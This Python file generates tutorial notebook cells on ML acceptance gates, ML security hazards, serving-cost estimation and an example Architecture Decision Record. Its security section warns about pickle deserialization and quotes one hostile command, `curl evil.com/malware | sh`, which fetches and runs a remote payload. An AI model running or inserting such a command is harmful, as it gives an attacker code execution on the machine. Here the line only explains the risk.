"""part06_mlops_security_cost_adrs.py
Sections 18 through 21:
- Section 18: MLOps, CI/CD, and Automated Training (Acceptance Gate, Champion vs Challenger, Safe Rollback)
- Section 19: Security, Privacy, and Governance (Pickle Attacks, PII Redaction, Model Cards)
- Section 20: Cost Optimization and Resource Planning (Interactive TCO Calculator, Cloud Cost Profiles)
- Section 21: Architecture Decision Records (ADRs) (Standard Template & Full Production ADR-001)
"""

def get_cells():
    cells = []

    # Section 18
    cells.append(("markdown", """# SECTION 18 — MLOps, CI/CD, and Automated Training

### 18.1 Continuous Integration and Continuous Training (CI/CD/CT)
In traditional software, CI/CD tests code syntax, unit tests, and builds container images. In machine learning, **data is code**, requiring a third dimension: **Continuous Training (CT)**.

```
+----------------------------------------------------------------------------------------------------+
|                                    AUTOMATED CT PIPELINE                                           |
|                                                                                                    |
| [Trigger: Drift Alert / Schedule]                                                                  |
|      |                                                                                             |
|      v                                                                                             |
| 1. [Data Validation Gate] ---> If missingness > 5% or schema mismatch: ABORT PIPELINE!             |
|      |                                                                                             |
|      v                                                                                             |
| 2. [Model Training] ---------> Fit Candidate Pipeline on fresh historical curated partition         |
|      |                                                                                             |
|      v                                                                                             |
| 3. [Evaluation Gate] --------> Compare Candidate vs Production Champion on identical holdout test: |
|                                - MAE must improve by >= 3.0%                                       |
|                                - Inference latency must be <= 15 ms                                |
|                                - Zero NaN or infinite predictions                                  |
|      |                                                                                             |
|      +---> FAILED: Candidate REJECTED. Production Champion remains active. Alert emitted.          |
|      |                                                                                             |
|      +---> PASSED: Register Candidate as 'APPROVED' in Model Registry.                             |
|                  |                                                                                 |
|                  v                                                                                 |
| 4. [Deployment Gate] --------> Canary roll-out (10% traffic) -> Full Promotion -> Instant Rollback |
+----------------------------------------------------------------------------------------------------+
```

---

### 18.2 Orchestration vs. Training Pipelines
- **Training Pipeline (Code-Level):** A scikit-learn `Pipeline` or PyTorch script executing feature transforms and model fitting on a single machine.
- **Orchestration System (Platform-Level):** Apache Airflow, Prefect, Kubeflow Pipelines, Dagster. Manages distributed dependencies, scheduled retries, task isolation across worker pods, Slack notifications, and SLA monitoring.

---

### 18.3 Implementation of an Automated Model Acceptance Gate
Let us write a complete Python workflow that trains a candidate model, compares it against the active production champion on an unseen holdout set, and enforces strict acceptance gates.
"""))

    # Section 18 Code
    cells.append(("code", """import numpy as np
import pandas as pd
from sklearn.ensemble import HistGradientBoostingRegressor
from sklearn.linear_model import Ridge
from sklearn.metrics import mean_absolute_error
import time

# 1. Generate Training and Holdout Test Datasets
n_train = 3000
n_test = 800

def generate_housing_data(n: int) -> pd.DataFrame:
    sqft = rng.normal(1900, 450, size=n)
    beds = rng.integers(1, 6, size=n)
    baths = np.maximum(1.0, np.round(beds * 0.7 + rng.normal(0, 0.4, size=n)))
    # Non-linear valuation relationship
    price = 150000 + (sqft * 320) + (beds * 35000) + (baths * 25000) + (sqft * beds * 15) + rng.normal(0, 35000, size=n)
    return pd.DataFrame({"sq_footage": sqft, "bedrooms": beds, "bathrooms": baths, "price": price})

df_train_ct = generate_housing_data(n_train)
df_test_ct = generate_housing_data(n_test)

X_tr = df_train_ct[["sq_footage", "bedrooms", "bathrooms"]]
y_tr = df_train_ct["price"]
X_te = df_test_ct[["sq_footage", "bedrooms", "bathrooms"]]
y_te = df_test_ct["price"]

# 2. Existing Production Champion Model (Baseline Linear Model)
champion_model = Ridge(alpha=100.0)
champion_model.fit(X_tr, y_tr)
champion_preds = champion_model.predict(X_te)
champion_mae = mean_absolute_error(y_te, champion_preds)

# 3. Candidate Model 1 (HistGradientBoosting - Captures non-linear interactions)
candidate_1 = HistGradientBoostingRegressor(max_iter=50, random_state=RANDOM_STATE)
candidate_1.fit(X_tr, y_tr)

# 4. Candidate Model 2 (Underfitted / Degraded Candidate)
candidate_2 = Ridge(alpha=1e7) # Severely over-regularized dummy
candidate_2.fit(X_tr, y_tr)

# 5. Production Acceptance Gate Function
def evaluate_model_acceptance_gate(candidate_estimator, champion_mae_baseline: float, X_eval, y_eval) -> dict:
    t_start = time.perf_counter()
    preds = candidate_estimator.predict(X_eval)
    latency_ms = (time.perf_counter() - t_start) * 1000.0 / len(X_eval)
    
    cand_mae = mean_absolute_error(y_eval, preds)
    improvement_pct = ((champion_mae_baseline - cand_mae) / champion_mae_baseline) * 100.0
    has_nans = np.isnan(preds).any()
    
    # Gate Acceptance Criteria
    CRITERIA_MIN_IMPROVEMENT_PCT = 3.0 # Must improve by at least 3%
    CRITERIA_MAX_PER_ROW_LATENCY_MS = 2.0 # Sub-2ms per record
    
    passed_accuracy = improvement_pct >= CRITERIA_MIN_IMPROVEMENT_PCT
    passed_latency = latency_ms <= CRITERIA_MAX_PER_ROW_LATENCY_MS
    passed_robustness = not has_nans
    
    overall_promoted = passed_accuracy and passed_latency and passed_robustness
    
    return {
        "candidate_mae": round(cand_mae, 2),
        "champion_mae": round(champion_mae_baseline, 2),
        "improvement_pct": round(improvement_pct, 2),
        "latency_ms_per_record": round(latency_ms, 4),
        "passed_accuracy_gate": passed_accuracy,
        "passed_latency_gate": passed_latency,
        "passed_robustness_gate": passed_robustness,
        "promotion_decision": "PROMOTED_TO_PRODUCTION" if overall_promoted else "REJECTED_GATES_FAILED"
    }

# Run Acceptance Gates on Both Candidates
res_candidate_1 = evaluate_model_acceptance_gate(candidate_1, champion_mae, X_te, y_te)
res_candidate_2 = evaluate_model_acceptance_gate(candidate_2, champion_mae, X_te, y_te)

print("=" * 70)
print("AUTOMATED CI/CD MODEL ACCEPTANCE GATE RESULTS")
print("=" * 70)
print(f"Production Champion MAE: ${champion_mae:,.2f}")
print("-" * 70)
print("Candidate 1 (Gradient Boosting):")
print(f"  MAE: ${res_candidate_1['candidate_mae']:,.2f} | Improvement: {res_candidate_1['improvement_pct']}%")
print(f"  Decision: >>> {res_candidate_1['promotion_decision']} <<<")
print("-" * 70)
print("Candidate 2 (Degraded Model):")
print(f"  MAE: ${res_candidate_2['candidate_mae']:,.2f} | Improvement: {res_candidate_2['improvement_pct']}%")
print(f"  Decision: >>> {res_candidate_2['promotion_decision']} <<<")
print("=" * 70)
"""))

    # Section 19
    cells.append(("markdown", """# SECTION 19 — Security, Privacy, and Governance

### 19.1 Enterprise ML Security Hazards
Machine learning systems introduce unique attack surfaces that traditional web firewalls cannot prevent:

1. **Arbitrary Code Execution via Unpickling:** Python's standard `pickle` and un-restricted `joblib.load()` are fundamentally insecure. A serialized pickle file can contain arbitrary bytecode (e.g., executing `os.system('curl evil.com/malware | sh')`). **Never deserialize untrusted model files downloaded over public networks without verifying cryptographic SHA-256 signatures.** Prefer safer serialization formats like Safetensors or ONNX when possible.
2. **Data Poisoning Attacks:** Malicious actors inject subtly perturbed records into training data (e.g., fraudulent listings with inflated prices) to create systematic backdoors in the model.
3. **Model Inversion & Membership Inference:** By systematically probing a public prediction API with millions of queries, attackers can reconstruct sensitive training features (e.g., determining whether a specific patient's medical record was in the training dataset).
4. **Data Leakage in Logging:** Application logs that record raw request payloads can inadvertently log Personally Identifiable Information (PII) like social security numbers, credit cards, or home addresses, directly violating GDPR and HIPAA regulations.

---

### 19.2 Responsible AI and Governance: Model Cards
Enterprise governance requires transparency and accountability. Every production machine learning model must be accompanied by a formal **Model Card** documenting:
- **Model Details:** Algorithm type, version hash, training date, authoring team.
- **Intended Use:** Specific business domains where predictions are certified.
- **Out-of-Scope Use Cases:** Scenarios where the model must NEVER be used (e.g., using a house price model for legal credit underwriting without demographic auditing).
- **Subgroup Fairness:** Disaggregated performance across geographical zones, price tiers, and protected demographic categories.
"""))

    # Section 20
    cells.append(("markdown", """# SECTION 20 — Cost Optimization and Resource Planning

### 20.1 Total Cost of Ownership (TCO) in ML Systems
The true cost of an ML system is not merely the cloud compute bill; it encompasses the full architectural lifecycle:

```
Total Cost of Ownership (TCO) = Infrastructure Compute (Training + Inference)
                              + Data Storage & Ingress/Egress Bandwidth
                              + Telemetry & Monitoring SaaS Fees
                              + Engineering Maintenance & Incident Support
```

---

### 20.2 Serving Architecture Cost Comparison
- **Batch Inference:** Most cost-effective. Runs on ephemeral spot instances that spin up, score millions of records at maximum CPU saturation, write to disk, and shut down. Compute utilization is 100%.
- **Serverless (Cloud Run / Lambda):** Cost-effective for low-to-medium traffic with unpredictable idle periods. Scales to zero when no traffic arrives.
- **Dedicated Real-Time VMs (24/7):** Expensive. Must be provisioned for peak traffic plus safety margins, resulting in average CPU utilization of only 15%–30% during off-peak night hours.

Let us build an interactive, configurable Python planning calculator estimating monthly infrastructure costs across serving paradigms.
"""))

    # Section 20 Code
    cells.append(("code", """# Configurable Enterprise Cost Estimation Model (Planning Assumptions)
def estimate_monthly_ml_infrastructure_cost(
    requests_per_day: int,
    avg_inference_latency_ms: float,
    storage_gb: float,
    num_retrainings_per_month: int,
    cost_per_cpu_hour_usd: float = 0.048, # Standard cloud 2-vCPU node
    cost_per_gb_storage_usd: float = 0.023 # Standard S3 object storage
) -> dict:
    \"\"\"Calculates architectural cost estimates across serving paradigms.\"\"\"
    
    # 1. Storage Cost
    monthly_storage_cost = storage_gb * cost_per_gb_storage_usd
    
    # 2. Retraining Compute Cost (Assuming 1.5 hours per training run)
    retraining_hours = num_retrainings_per_month * 1.5
    monthly_retraining_cost = retraining_hours * cost_per_cpu_hour_usd
    
    # 3. Inference Cost Paradigm A: Dedicated 24/7 Cloud VM (2 instances for HA)
    dedicated_vm_hours = 24 * 30.5 * 2 # 2 nodes running 24/7
    monthly_dedicated_inference = dedicated_vm_hours * cost_per_cpu_hour_usd
    total_dedicated_cost = monthly_storage_cost + monthly_retraining_cost + monthly_dedicated_inference
    
    # 4. Inference Cost Paradigm B: Serverless Pay-Per-Request (Active CPU compute seconds)
    total_monthly_requests = requests_per_day * 30.5
    total_compute_seconds = total_monthly_requests * (avg_inference_latency_ms / 1000.0)
    serverless_cpu_hours = total_compute_seconds / 3600.0
    # Serverless has ~20% management markup over raw compute
    monthly_serverless_inference = serverless_cpu_hours * (cost_per_cpu_hour_usd * 1.20)
    total_serverless_cost = monthly_storage_cost + monthly_retraining_cost + monthly_serverless_inference
    
    # 5. Inference Cost Paradigm C: Daily Batch Scoring (Runs 20 mins every midnight)
    batch_daily_hours = (20.0 / 60.0) * 30.5
    monthly_batch_inference = batch_daily_hours * cost_per_cpu_hour_usd
    total_batch_cost = monthly_storage_cost + monthly_retraining_cost + monthly_batch_inference
    
    return {
        "monthly_requests": int(total_monthly_requests),
        "storage_cost_usd": round(monthly_storage_cost, 2),
        "retraining_cost_usd": round(monthly_retraining_cost, 2),
        "dedicated_24_7_total_usd": round(total_dedicated_cost, 2),
        "serverless_total_usd": round(total_serverless_cost, 2),
        "batch_scoring_total_usd": round(total_batch_cost, 2)
    }

# Run Scenario: 100,000 requests/day, 12 ms latency, 250 GB storage, 4 retrainings/month
cost_scenario = estimate_monthly_ml_infrastructure_cost(
    requests_per_day=100000,
    avg_inference_latency_ms=12.0,
    storage_gb=250.0,
    num_retrainings_per_month=4
)

print("=" * 70)
print("ENTERPRISE INFRASTRUCTURE COST ESTIMATION BENCHMARK (PLANNING ESTIMATE)")
print("=" * 70)
print(f"Monthly Request Volume:        {cost_scenario['monthly_requests']:,} requests")
print(f"Monthly Storage & Lake Cost:   ${cost_scenario['storage_cost_usd']:.2f}")
print(f"Monthly Retraining Cost:       ${cost_scenario['retraining_cost_usd']:.2f}")
print("-" * 70)
print(f"Total TCO (Dedicated 24/7 VM): ${cost_scenario['dedicated_24_7_total_usd']:.2f}/month (High idle overhead)")
print(f"Total TCO (Serverless Pay-Per):${cost_scenario['serverless_total_usd']:.2f}/month (Scales with usage)")
print(f"Total TCO (Daily Batch Run):   ${cost_scenario['batch_scoring_total_usd']:.2f}/month (Most cost-effective)")
print("=" * 70)
print("Takeaway: Batch scoring saves over 85% in infrastructure costs if real-time")
print("synchronous responses are not strictly required by the business.")
"""))

    # Section 21
    cells.append(("markdown", """# SECTION 21 — Architecture Decision Records (ADRs)

### 21.1 What Is an Architecture Decision Record (ADR)?
An **Architecture Decision Record (ADR)** is a lightweight software engineering document that captures an important architectural decision, including its context, alternatives considered, technical rationale, and trade-offs.

Without ADRs, engineering teams suffer from *organizational amnesia*:
- New engineers arrive and ask, *"Why did we choose batch scoring instead of a real-time REST API?"*
- Teams waste weeks re-debating settled questions without understanding past business constraints.

---

### 21.2 Production ADR Example: ADR-001

```markdown
# ADR-001: Selection of Batch Scoring Architecture for Daily Property Valuation

## Status
ACCEPTED

## Context & Problem Statement
The Real Estate Analytics division requires property valuations for 2,500,000 residential 
homes across California. The valuations are consumed by morning portfolio risk dashboards, 
investor reports, and overnight mortgage underwriting aggregations. 
Currently, an experimental FastAPI endpoint exists, but stakeholders are experiencing 
intermittent timeouts during high-volume query bursts.

## Decision Drivers
- High throughput requirement: 2.5 million homes must be scored within a 4-hour night window.
- Cost constraints: Infrastructure compute budget is capped at $150/month.
- Latency tolerance: Users inspect valuations during business hours; predictions do NOT need 
  sub-second freshness.
- Operational simplicity: Team lacks dedicated 24/7 SRE engineers for Kubernetes cluster management.

## Considered Options
1. Option 1: Multi-replica Real-Time REST API behind Kubernetes Load Balancer.
2. Option 2: Serverless AWS Lambda concurrent fan-out.
3. Option 3: Daily Scheduled Chunked Batch Scoring Pipeline saving directly to PostgreSQL/Parquet.

## Decision Outcome
Selected Option 3: Daily Scheduled Chunked Batch Scoring Pipeline.

### Positive Consequences
- Exceptional Cost Efficiency: Scores 2.5 million properties in 45 minutes using ephemeral 
  CPU spot compute, costing < $18/month (compared to $280/month for dedicated Kubernetes clusters).
- Operational Resilience: No live servers to monitor at 3:00 AM; failed jobs are automatically 
  retried by the orchestrator.
- Deterministic Performance: Database queries hit precomputed indexed values with sub-millisecond 
  response times for web dashboards.

### Negative Consequences & Trade-offs
- Valuations are updated once every 24 hours. A property remodeled at 2:00 PM will not reflect 
  an updated valuation until the next morning's batch run.

## When Would This Decision Be Re-evaluated?
If the product introduces a consumer-facing interactive renovation tool where users adjust 
bedroom counts or square footage dynamically on a slider, a real-time REST API must be added 
specifically for on-demand interactive requests.
```
"""))

    return cells
